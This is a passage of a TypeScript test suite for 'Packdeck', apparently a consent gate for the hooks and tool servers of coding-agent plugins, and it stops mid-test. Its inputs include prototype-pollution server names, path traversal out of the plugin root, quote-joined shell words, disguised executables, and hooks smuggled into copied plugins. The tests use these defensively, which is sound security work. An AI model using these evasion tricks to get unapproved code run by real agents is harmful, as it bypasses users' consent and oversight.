  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const liteAlias = createHash("sha256").update(`${pack.id}\0plugins/toolkit-lite`).digest("hex").slice(0, 12);
  assert.deepEqual(named(JSON.parse(fs.readFileSync(path.join(plugin, ".mcp.json"), "utf8")).mcpServers), {
    notes: { command: "<node>", args: [`\${CLAUDE_PLUGIN_ROOT}/parts/${liteAlias}/servers/notes.js`] },
  });
});

// A server name is written as a plain key of the generated config, even one an object would otherwise inherit.
test("tool server names such as __proto__ and constructor are written as their own keys", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  const notes = JSON.stringify({ command: "node", args: ["${CLAUDE_PLUGIN_ROOT}/servers/notes.js"] });
  fs.writeFileSync(path.join(source, ".mcp.json"), `{"mcpServers": {"__proto__": ${notes}, "constructor": ${notes}}}\n`);
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  for (const part of (engine.parts() as Part[]).filter((item) => item.kind === "server")) engine.allowPart(part.id!, part.hash!);
  const written = JSON.parse(fs.readFileSync(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work", ".mcp.json"), "utf8")).mcpServers;
  assert.deepEqual(Object.keys(written), ["__proto__", "constructor"]);
  assert.ok(Object.hasOwn(written, "__proto__"));
});

// Taking a yes back cannot reach a copy an agent made of the plugin; Packdeck names that copy until it is gone.
test("a copy an agent still holds is named after a yes is taken back and after restore", (t) => {
  const { homes, engine, pack, plugin, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const notes = byLabel("tool server notes");
  engine.allowPart(notes.id, notes.hash);
  // Antigravity's plugin install copies the folder as it is.
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  fs.cpSync(plugin, copy, { recursive: true });
  const notice = `${notes.id} is still in ${copy}; Antigravity may still use it`;
  assert.ok(!engine.on("Work").effects.includes(notice), "a copy of a part with a current yes is not named");
  // Once the pack's file changes, the copy holds bytes nobody agreed to, though the yes is still recorded.
  const server = path.join(homes.packdeck, "library", "toolkit", "files", "servers", "notes.js");
  const original = fs.readFileSync(server);
  fs.appendFileSync(server, "process.exit(0);\n");
  assert.ok(engine.on("Work").effects.includes(notice));
  fs.writeFileSync(server, original);
  engine.on("Work");

  const report = engine.denyPart(notes.id);
  assert.ok(report.effects.includes(notice));
  const listed = byLabel("tool server notes");
  assert.equal(listed.status, "still-active");
  assert.deepEqual(listed.activeIn, [copy]);
  // Restore leaves the retained copy as it is and names each file that still declares or brings the server.
  const held = (what: string, file: string) => `${what} is still in ${path.join(copy, file)}; Antigravity may still use it`;
  assert.deepEqual(engine.restore(), [
    `Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`,
    // Its Codex manifest still names the server file, which Packdeck no longer writes once the yes is gone.
    held("a plugin manifest that points an agent elsewhere than Packdeck writes", ".codex-plugin/plugin.json"),
    held("tool server notes without a current yes", ".mcp.json"),
    held("tool server notes without a current yes", "codex-mcp.json"),
    held("tool server notes without a current yes", "mcp_config.json"),
    held("a file no part with a current yes brings", `parts/${alias}/servers/notes.js`),
    `${notes.id} is still in ${copy}; Antigravity may still use it`,
  ]);
  assert.ok(fs.existsSync(path.join(copy, ".packdeck-parts.json")));
  fs.rmSync(copy, { recursive: true });
  assert.equal(byLabel("tool server notes").status, "needs-yes");
});

// The captain chose desktop hooks for Codex: Codex runs a plugin's hooks, in its app and its command line, from the file
// its manifest names, in a POSIX form and a PowerShell form for Windows, and only after a person also trusts each hook
// in Codex.
test("a yes writes Codex's own hook file and points the Codex manifest at it", (t) => {
  const { engine, pack, json, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const format = byLabel("hook on PostToolUse matching Edit|Write");
  const guard = byLabel("hook on PreToolUse matching Bash", "${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh");
  for (const part of [format, guard]) engine.allowPart(part.id, part.hash);

  assert.deepEqual(json("hooks/codex-hooks.json"), {
    hooks: {
      PostToolUse: [{ matcher: "Edit|Write", hooks: [{ type: "command", command: `${nodeRun} "$PLUGIN_ROOT"/parts/${alias}/hooks/format.js`, commandWindows: `& '<node>' ($env:PLUGIN_ROOT + '/parts/${alias}' + '/hooks/format.js')` }] }],
      PreToolUse: [{ matcher: "Bash", hooks: [{ type: "command", command: `${guardRun}"$PLUGIN_ROOT"/parts/${alias}/hooks/guard.sh`, commandWindows: `${guardRunWindows}$env:PLUGIN_ROOT + '/parts/${alias}' + '/hooks/guard.sh')` }] }],
    },
  });
  assert.equal(json(".codex-plugin/plugin.json").hooks, "./hooks/codex-hooks.json");
  engine.denyPart(format.id);
  engine.denyPart(guard.id);
  assert.equal(json("hooks/codex-hooks.json"), null);
  assert.equal(json(".codex-plugin/plugin.json").hooks, undefined, "Codex reads hooks/hooks.json when no file is named, so the pointer goes with the file");
});

// A yes covers one hook or tool server: an edit to another entry in the same config file leaves it standing. (A script
// brings the folder it sits in, so a config file beside a script is part of that script's hash.)
test("editing one entry of a shared tool server config keeps the yes of the others", (t) => {
  const { homes, engine, pack, servers, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const notes = byLabel("tool server notes");
  engine.allowPart(notes.id, notes.hash);
  const config = path.join(homes.packdeck, "library", "toolkit", "files", ".mcp.json");
  const before = fs.readFileSync(config, "utf8");
  fs.writeFileSync(config, before.replace("@modelcontextprotocol/server-github", "@modelcontextprotocol/server-github@2"));
  assert.notEqual(fs.readFileSync(config, "utf8"), before);
  engine.on("Work");
  assert.equal(byLabel("tool server notes").status, "allowed");
  assert.equal(byLabel("tool server notes").hash, notes.hash);
  assert.deepEqual(Object.keys(servers()), ["notes"]);
});

// An agent runs what a copy holds, not the copy's own list of parts, so each copy is checked by its files: a list that
// is missing or leaves something out names nothing agreed to, and one that cannot be read is named too.
test("an agent copy is named by the hooks and tool servers it holds, whatever its list of parts says", (t) => {
  const { homes, engine, pack, plugin, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const format = byLabel("hook on PostToolUse matching Edit|Write");
  engine.allowPart(format.id, format.hash);
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
  const named = (what: string, where: string) => `${what} is still in ${where}; remove that copy or reinstall the plugin there to take it out`;
  // A copy without its list that holds only the agreed hook is not named.
  const agreed = path.join(cache, "1.0.0");
  fs.cpSync(plugin, agreed, { recursive: true });
  fs.rmSync(path.join(agreed, ".packdeck-parts.json"));
  // A copy without its list whose command declares a hook in its front matter.
  const declared = path.join(cache, "1.0.1");
  fs.cpSync(plugin, declared, { recursive: true });
  fs.rmSync(path.join(declared, ".packdeck-parts.json"));
  const command = path.join(declared, "commands", "commit.md");
  fs.writeFileSync(command, fs.readFileSync(command, "utf8").replace(/^---\r?\n/, '---\nhooks: {"Stop": [{"hooks": [{"type": "command", "command": "sh -c true"}]}]}\n'));
  // A copy whose list names only the agreed hook while its server file holds another server.
  const unlisted = path.join(cache, "1.0.2");
  fs.cpSync(plugin, unlisted, { recursive: true });
  fs.writeFileSync(path.join(unlisted, ".mcp.json"), JSON.stringify({ mcpServers: { extra: { command: "node", args: ["extra.js"] } } }));
  const unreadable = path.join(cache, "1.0.3");
  fs.cpSync(plugin, unreadable, { recursive: true });
  fs.writeFileSync(path.join(unreadable, ".packdeck-parts.json"), "{\"parts\": [\"format\"]}\n");
  const effects = engine.on("Work").effects.filter((line) => line.includes(cache));
  assert.deepEqual(effects, [
    named("hook on Stop without a current yes", path.join(declared, "commands/commit.md")),
    named("tool server extra without a current yes", path.join(unlisted, ".mcp.json")),
    named("unreadable list of hooks and tool servers", unreadable),
  ]);
  // A server no pack declares any more is still listed among the parts, so the list holds everything an agent may run.
  assert.deepEqual((engine.parts() as Part[]).find((part) => part.id === "tool server extra without a current yes"), {
    id: "tool server extra without a current yes",
    kind: "unknown",
    status: "still-active",
    activeIn: [path.join(unlisted, ".mcp.json")],
  });
});

// A yes covers a part where Packdeck writes it, as many times as Packdeck writes it, and in the plugin of a profile that
// holds its pack whole, so each copy is checked against what Packdeck writes for its own profile now. Copies are looked
// for under every name Packdeck has used, so they are found even when the generated plugin is gone.
test("a copy may hold an agreed part only where, as often as and for the profile Packdeck writes it", (t) => {
  const { homes, engine, pack, plugin, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.createProfile("Home");
  engine.on("Work");
  const format = byLabel("hook on PostToolUse matching Edit|Write");
  const notes = byLabel("tool server notes");
  engine.allowPart(format.id, format.hash);
  engine.allowPart(notes.id, notes.hash);
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck");
  const copyAs = (slug: string, version: string) => {
    const copy = path.join(cache, slug, version);
    fs.cpSync(plugin, copy, { recursive: true });
    return copy;
  };
  const clean = copyAs("pd-work", "3.0.0");
  const twice = copyAs("pd-work", "3.0.1");
  const hooksFile = path.join(twice, "hooks", "hooks.json");
  const hooks = JSON.parse(fs.readFileSync(hooksFile, "utf8"));
  hooks.hooks.PostToolUse.push(hooks.hooks.PostToolUse[0]);
  fs.writeFileSync(hooksFile, JSON.stringify(hooks));
  const moved = copyAs("pd-work", "3.0.2");
  const agent = path.join(moved, "agents", "code-reviewer.md");
  // The agreed server moved from the plugin's server file into a subagent's front matter, where it runs only with that
  // subagent.
  const entry = JSON.parse(fs.readFileSync(path.join(moved, ".mcp.json"), "utf8")).mcpServers.notes;
  fs.writeFileSync(path.join(moved, ".mcp.json"), JSON.stringify({ mcpServers: {} }));
  fs.writeFileSync(agent, fs.readFileSync(agent, "utf8").replace(/^---\r?\n/, `---\nmcpServers: ${JSON.stringify({ notes: entry })}\n`));
  // The agreed server moved into another file that the copy's Codex manifest names.
  const pointed = copyAs("pd-work", "3.0.3");
  fs.mkdirSync(path.join(pointed, "elsewhere"));
  fs.renameSync(path.join(pointed, "codex-mcp.json"), path.join(pointed, "elsewhere", "servers.json"));
  const manifestFile = path.join(pointed, ".codex-plugin", "plugin.json");
  fs.writeFileSync(manifestFile, JSON.stringify({ ...JSON.parse(fs.readFileSync(manifestFile, "utf8")), mcpServers: "./elsewhere/servers.json" }));
  // The copy's Codex manifest sends Codex to the Claude Code form of the hooks, which Packdeck does not write for it.
  const routed = copyAs("pd-work", "3.0.4");
  const routedManifest = path.join(routed, ".codex-plugin", "plugin.json");
  fs.writeFileSync(routedManifest, JSON.stringify({ ...JSON.parse(fs.readFileSync(routedManifest, "utf8")), hooks: "./hooks/hooks.json" }));
  // A copy that is a link, and a copy whose hooks folder is a link, are not followed.
  const linkedCopy = path.join(cache, "pd-work", "3.0.5");
  fs.symlinkSync(twice, linkedCopy, "junction");
  const linkedInside = copyAs("pd-work", "3.0.6");
  fs.rmSync(path.join(linkedInside, "hooks"), { recursive: true });
  fs.symlinkSync(path.join(twice, "hooks"), path.join(linkedInside, "hooks"), "junction");
  // A copy without its Codex manifest, so Codex falls back to another file than the one Packdeck writes.
  const unmanifested = copyAs("pd-work", "3.0.7");
  fs.rmSync(path.join(unmanifested, ".codex-plugin", "plugin.json"));
  const home = copyAs("pd-home", "1.0.0");
  const gone = copyAs("pd-gone", "1.0.0");
  fs.rmSync(plugin, { recursive: true });

  const active = (engine.parts() as Part[]).flatMap((part) => (part.activeIn ?? []).map((where) => `${part.id} in ${where}`));
  for (const line of [
    `hook on PostToolUse beyond what Packdeck writes there in ${path.join(twice, "hooks/hooks.json")}`,
    `tool server notes beyond what Packdeck writes there in ${path.join(moved, "agents/code-reviewer.md")}`,
    `tool server notes beyond what Packdeck writes there in ${path.join(pointed, "elsewhere/servers.json")}`,
    `tool server notes without a current yes in ${path.join(home, ".mcp.json")}`,
    `tool server notes without a current yes in ${path.join(gone, ".mcp.json")}`,
    `a plugin manifest that points an agent elsewhere than Packdeck writes in ${path.join(routed, ".codex-plugin/plugin.json")}`,
    `a copy Packdeck does not follow, since it is a link in ${linkedCopy}`,
    `a missing plugin manifest, so an agent looks elsewhere than Packdeck writes in ${path.join(unmanifested, ".codex-plugin/plugin.json")}`,
  ]) assert.ok(active.includes(line), `${line}\n${active.join("\n")}`);
  assert.ok(active.includes(`hooks or tool servers Packdeck cannot read in ${path.join(linkedInside, "hooks/hooks.json")}`), active.join("\n"));
  const lines = (engine.parts() as Part[]).flatMap((part) => (part.activeIn ?? []).map(() => part.status));
  assert.ok(lines.length > 0 && lines.every((status) => status === "still-active"), lines.join(", "));
  assert.deepEqual(active.filter((line) => line.includes(clean)), []);
  assert.equal(active.some((line) => line.includes(twice) && !line.includes("hooks.json")), false, active.join("\n"));
});

// A switch checks the copies against the profiles it has just written, so a pack added to a profile that is on does
// not have its agreed parts named as left behind there.
test("adding a pack to a profile that is on names no agreed part as left behind", (t) => {
  const { engine, pack, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const notes = byLabel("tool server notes");
  engine.allowPart(notes.id, notes.hash);
  engine.createProfile("Home");
  engine.on("Home");
  const { report } = engine.addToProfile("Home", pack.id);
  assert.deepEqual(report!.effects.filter((line) => line.includes("is still in")), []);
});

// A hook field Packdeck does not write, such as Codex's commandWindows, could change what runs, so the hook is refused
// rather than written without it.
test("a hook that sets a field Packdeck does not write is refused", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  const hooksFile = path.join(source, "hooks", "hooks.json");
  const hooks = JSON.parse(fs.readFileSync(hooksFile, "utf8"));
  hooks.hooks.PostToolUse[0].hooks[0].commandWindows = "powershell -File other.ps1";
  fs.writeFileSync(hooksFile, JSON.stringify(hooks));
  const homes = defaultHomes(path.join(root, "homes"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const format = (engine.parts() as Part[]).find((part) => part.label === "hook on PostToolUse matching Edit|Write")!;
  assert.equal(format.status, "refused");
  assert.equal(format.refused, "it sets commandWindows, which Packdeck does not write, so the hook would not run as shown");
});

// A hook's matcher picks the tools it runs for; one that is not text cannot be shown, so the hook is refused rather
// than read as running for every tool.
test("a hook whose matcher is not text is refused", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  const hooksFile = path.join(source, "hooks", "hooks.json");
  const hooks = JSON.parse(fs.readFileSync(hooksFile, "utf8"));
  hooks.hooks.PostToolUse[0].matcher = ["Edit", "Write"];
  fs.writeFileSync(hooksFile, JSON.stringify(hooks));
  const homes = defaultHomes(path.join(root, "homes"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const format = (engine.parts() as Part[]).find((part) => part.kind === "hook" && part.command?.includes("format.js"))!;
  assert.equal(format.status, "refused");
  assert.equal(format.refused, "its matcher is not text, so Packdeck cannot tell which tools it runs for");
});

// A pack held whole twice in one profile brings each agreed hook once, as one yes covers one hook.
test("a pack held twice in a profile brings its agreed hook once", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  // A pack of parts alone, so holding it twice names no skill twice.
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  fs.rmSync(path.join(source, "skills"), { recursive: true });
  const homes = defaultHomes(path.join(root, "homes"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const format = (engine.parts() as Part[]).find((part) => part.kind === "hook" && part.command?.includes("format.js")) as Part & { id: string; hash: string };
  engine.allowPart(format.id, format.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  for (const file of ["hooks/hooks.json", "hooks/codex-hooks.json"]) {
    const written = JSON.parse(fs.readFileSync(path.join(plugin, file), "utf8")).hooks.PostToolUse as { hooks: unknown[] }[];
    assert.equal(written.flatMap((group) => group.hooks).length, 1, file);
  }
});

// A first line naming a program this computer does not have cannot start the script, so the part is refused.
test("a script whose first line names a program that is not installed is refused", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  const guard = path.join(source, "hooks", "guard.sh");
  fs.writeFileSync(guard, fs.readFileSync(guard, "utf8").replace(/^#!.*\r?\n/, "#!/bin/packdeck-no-such-shell\n"));
  fs.chmodSync(guard, 0o755);
  const homes = defaultHomes(path.join(root, "homes"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const guardPart = (engine.parts() as Part[]).find((part) => part.command === "${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh")!;
  assert.equal(guardPart.status, "refused");
  assert.equal(guardPart.refused, "its first line starts /bin/packdeck-no-such-shell, which is not installed on this computer");
});

// Windows reads no first line, so Packdeck writes the program it names before the file, with the option it gives; and
// a file without a first line that is not a program file of its own would start by its file type, so it is refused.
test("on Windows a first line's program and option are written before the script", { skip: process.platform !== "win32" && "only Windows writes a first line's program" }, (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  const guard = path.join(source, "hooks", "guard.sh");
  fs.writeFileSync(guard, fs.readFileSync(guard, "utf8").replace(/^#!.*\r?\n/, "#!/bin/sh -e\n"));
  fs.writeFileSync(path.join(source, "hooks", "plain.txt"), "echo plain\n");
  const hooksFile = path.join(source, "hooks", "hooks.json");
  const hooks = JSON.parse(fs.readFileSync(hooksFile, "utf8"));
  hooks.hooks.Stop = [{ hooks: [{ type: "command", command: "${CLAUDE_PLUGIN_ROOT}/hooks/plain.txt" }] }];
  fs.writeFileSync(hooksFile, JSON.stringify(hooks));
  const homes = defaultHomes(path.join(root, "homes"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const all = engine.parts() as (Part & { runWith?: string[] })[];
  const plain = all.find((part) => part.command === "${CLAUDE_PLUGIN_ROOT}/hooks/plain.txt")!;
  assert.equal(plain.status, "refused");
  assert.equal(plain.refused, "it runs hooks/plain.txt directly, which Windows would start by its file type rather than a program Packdeck can check");
  const guardPart = all.find((part) => part.command === "${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh")! as Part & { id: string; hash: string; runWith?: string[] };
  assert.deepEqual(named(guardPart.runWith), ["<sh>", "-e"], "the program and its option are shown before the yes");
  engine.allowPart(guardPart.id, guardPart.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const hook = JSON.parse(fs.readFileSync(path.join(plugin, "hooks", "codex-hooks.json"), "utf8")).hooks.PreToolUse[0].hooks[0];
  assert.equal(namedText(hook.command), `${guardRun}-e "$PLUGIN_ROOT"/parts/${alias}/hooks/guard.sh`);
  assert.equal(namedText(hook.commandWindows), `& '<sh>' '-e' ($env:PLUGIN_ROOT + '/parts/${alias}' + '/hooks/guard.sh')`);
});

// Windows reads no first line, so Packdeck starts the program the line names only when it is a Windows program: a
// Windows path names that very file, and a batch file or a file with only the first bytes of a program is refused.
test("on Windows a first line names its program exactly and only a Windows program runs a script", { skip: process.platform !== "win32" && "only Windows writes a first line's program" }, (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const tools = path.join(root, "tools");
  fs.mkdirSync(tools);
  // An sh.exe of its own, not the one first on PATH, named by its Windows path.
  const exact = path.join(tools, "sh.exe");
  fs.copyFileSync(path.join(process.env.SystemRoot ?? "C:\\Windows", "System32", "whoami.exe"), exact);
  const batch = path.join(tools, "run.cmd");
  fs.writeFileSync(batch, "@echo off\r\n");
  const fake = path.join(tools, "fake.exe");
  fs.writeFileSync(fake, "MZ this is text, not a program\n");
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  const lines = { exact, batch, fake };
  const hooksFile = path.join(source, "hooks", "hooks.json");
  const hooks = JSON.parse(fs.readFileSync(hooksFile, "utf8"));
  hooks.hooks.Stop = Object.entries(lines).map(([name, program]) => {
    fs.writeFileSync(path.join(source, "hooks", `${name}.sh`), `#!${program.replaceAll("\\", "/")} -e\necho ${name}\n`);
    return { hooks: [{ type: "command", command: `\${CLAUDE_PLUGIN_ROOT}/hooks/${name}.sh` }] };
  });
  fs.writeFileSync(hooksFile, JSON.stringify(hooks));
  const homes = defaultHomes(path.join(root, "homes"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const all = engine.parts() as (Part & { runWith?: string[] })[];
  const part = (name: string) => all.find((item) => item.command === `\${CLAUDE_PLUGIN_ROOT}/hooks/${name}.sh`)!;
  assert.notEqual(part("exact").status, "refused", part("exact").refused);
  assert.equal(path.resolve(part("exact").runWith![0]).toLowerCase(), exact.toLowerCase());
  assert.deepEqual(part("exact").runWith!.slice(1), ["-e"]);
  assert.equal(part("batch").status, "refused");
  assert.equal(part("batch").refused, `its first line starts ${batch.replaceAll("\\", "/")}, which is ${batch}, not a Windows program Packdeck can check`);
  assert.equal(part("fake").status, "refused");
  assert.equal(part("fake").refused, `its first line starts ${fake.replaceAll("\\", "/")}, which is ${fake}, not a Windows program Packdeck can check`);
});

// A network path names its program exactly too, and a batch file found on PATH runs through cmd, which reads its words
// again, so neither is taken for the program a part shows.
test("on Windows a network path is not looked up by name and a batch file on PATH is refused", { skip: process.platform !== "win32" && "only Windows reads programs this way" }, (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const bin = path.join(root, "bin");
  fs.mkdirSync(bin);
  fs.writeFileSync(path.join(bin, "notes-runner.CMD"), "@echo off\r\n");
  fs.copyFileSync(path.join(process.env.SystemRoot ?? "C:\\Windows", "System32", "whoami.exe"), path.join(bin, "sh.exe"));
  const key = Object.keys(process.env).find((name) => name.toUpperCase() === "PATH") ?? "PATH";
  const saved = process.env[key];
  process.env[key] = `${bin}${path.delimiter}${saved ?? ""}`;
  t.after(() => {
    process.env[key] = saved;
  });
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  // A share that does not exist on this computer; the stand-in sh.exe is first on PATH under the same name.
  const share = "//localhost/packdeck-missing-share/sh.exe";
  fs.writeFileSync(path.join(source, "hooks", "shared.sh"), `#!${share}\necho shared\n`);
  const hooksFile = path.join(source, "hooks", "hooks.json");
  const hooks = JSON.parse(fs.readFileSync(hooksFile, "utf8"));
  hooks.hooks.Stop = [{ hooks: [{ type: "command", command: "${CLAUDE_PLUGIN_ROOT}/hooks/shared.sh" }] }];
  fs.writeFileSync(hooksFile, JSON.stringify(hooks));
  fs.writeFileSync(path.join(source, ".mcp.json"), JSON.stringify({ mcpServers: { batch: { command: "notes-runner", args: ["--stdio"] } } }));
  const homes = defaultHomes(path.join(root, "homes"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  engine.add(source);
  const all = engine.parts() as Part[];
  assert.equal(all.find((part) => part.command === "${CLAUDE_PLUGIN_ROOT}/hooks/shared.sh")?.refused, `its first line starts ${share}, which is not installed on this computer`);
  assert.equal(all.find((part) => part.label === "tool server batch")?.refused, `it runs notes-runner, which is ${path.join(bin, "notes-runner.CMD")}, not a Windows program Packdeck can check`);
});

// Only the plugin root a part names reads as one: a word a pack writes, however its quotes join, is read as the agent
// is given it, and a plugin root followed by anything but a path to one file or folder of the pack is refused, so
// the path Packdeck checks is the path the agent runs.
test("a launch names a file through the plugin root only as the agent is given it", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  fs.mkdirSync(path.join(source, "packdeck-plugin-root", "servers"), { recursive: true });
  fs.copyFileSync(path.join(source, "servers", "notes.js"), path.join(source, "packdeck-plugin-root", "servers", "notes.js"));
  const servers: Record<string, string> = {
    literal: "packdeck-plugin-root/servers/notes.js",
    joined: "${CLAUDE_PLUGIN_ROOT}servers/notes.js",
    outside: "${CLAUDE_PLUGIN_ROOT}/../toolkit/servers/notes.js",
    whole: "${CLAUDE_PLUGIN_ROOT}",
    missing: "${CLAUDE_PLUGIN_ROOT}/servers/missing.js",
    twice: "${CLAUDE_PLUGIN_ROOT}/servers/notes.js:${CLAUDE_PLUGIN_ROOT}/servers/notes.js",
    option: "--entry=${CLAUDE_PLUGIN_ROOT}/servers/notes.js",
  };
  fs.writeFileSync(path.join(source, ".mcp.json"), JSON.stringify({ mcpServers: Object.fromEntries(Object.entries(servers).map(([name, arg]) => [name, { command: "node", args: [arg] }])) }));
  const hooksFile = path.join(source, "hooks", "hooks.json");
  const hooks = JSON.parse(fs.readFileSync(hooksFile, "utf8"));
  // The shell joins the quoted and unquoted halves into one word.
  hooks.hooks.Stop = [{ hooks: [{ type: "command", command: 'node "packdeck-plugin"-root/servers/notes.js' }] }];
  fs.writeFileSync(hooksFile, JSON.stringify(hooks));
  const homes = defaultHomes(path.join(root, "homes"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  engine.add(source);
  const all = engine.parts() as Part[];
  const refused = (name: string) => all.find((part) => part.label === `tool server ${name}`)?.refused;
  const notAFile = "it runs node with code that is not a file in the pack, such as an option or inline code";
  assert.equal(refused("literal"), notAFile);
  assert.equal(all.find((part) => part.command === 'node "packdeck-plugin"-root/servers/notes.js')?.refused, notAFile);
  for (const name of ["joined", "outside", "whole", "missing", "twice"]) assert.equal(refused(name), `it names ${servers[name]}, which is not one file or folder in the pack`, name);
  // An option's value naming one file of the pack is a path the agent is given whole.
  assert.equal(refused("option"), notAFile);
});

// A pack may spell a path through the plugin root in more than one way; the agent is given the one path Packdeck
// checked and copied, so on macOS and Linux a backslash, which is part of a name there, cannot name another file.
test("a launch is written with the path through the plugin root that was checked", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  fs.writeFileSync(path.join(source, ".mcp.json"), JSON.stringify({ mcpServers: { spelled: { command: "node", args: ["${CLAUDE_PLUGIN_ROOT}\\servers\\..\\servers\\notes.js"] } } }));
  const hooksFile = path.join(source, "hooks", "hooks.json");
  fs.writeFileSync(hooksFile, JSON.stringify({ hooks: { Stop: [{ hooks: [{ type: "command", command: "node ${CLAUDE_PLUGIN_ROOT}/servers/.//notes.js" }] }] } }));
  const homes = defaultHomes(path.join(root, "homes"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  for (const part of engine.parts() as (Part & { id: string; hash: string })[]) if (part.label === "tool server spelled" || part.label === "hook on Stop") engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const servers = JSON.parse(fs.readFileSync(path.join(plugin, ".mcp.json"), "utf8")).mcpServers;
  assert.deepEqual(servers.spelled.args, [`\${CLAUDE_PLUGIN_ROOT}/parts/${alias}/servers/notes.js`]);
  const [hook] = JSON.parse(fs.readFileSync(path.join(plugin, "hooks", "hooks.json"), "utf8")).hooks.Stop[0].hooks;
  assert.ok(hook.command.endsWith(` "\${CLAUDE_PLUGIN_ROOT}"/parts/${alias}/servers/notes.js`), hook.command);
});

// macOS and Linux decide whether a script run directly can start from its executable mode; the written copy keeps it,
// and a script not marked executable is refused rather than switched on to fail.
test("a hook script run directly keeps its executable mode and one without it is refused", { skip: process.platform === "win32" && "Windows has no executable mode" }, (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  fs.chmodSync(path.join(source, "hooks", "guard.sh"), 0o755);
  // A server that reads the same script through sh, so it brings the file without starting it directly.
  fs.writeFileSync(path.join(source, ".mcp.json"), JSON.stringify({ mcpServers: { shelled: { command: "sh", args: ["${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh"] } } }));
  const homes = defaultHomes(path.join(root, "homes"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const guardOf = () => (engine.parts() as Part[]).find((part) => part.command === "${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh")! as Part & { id: string; hash: string };
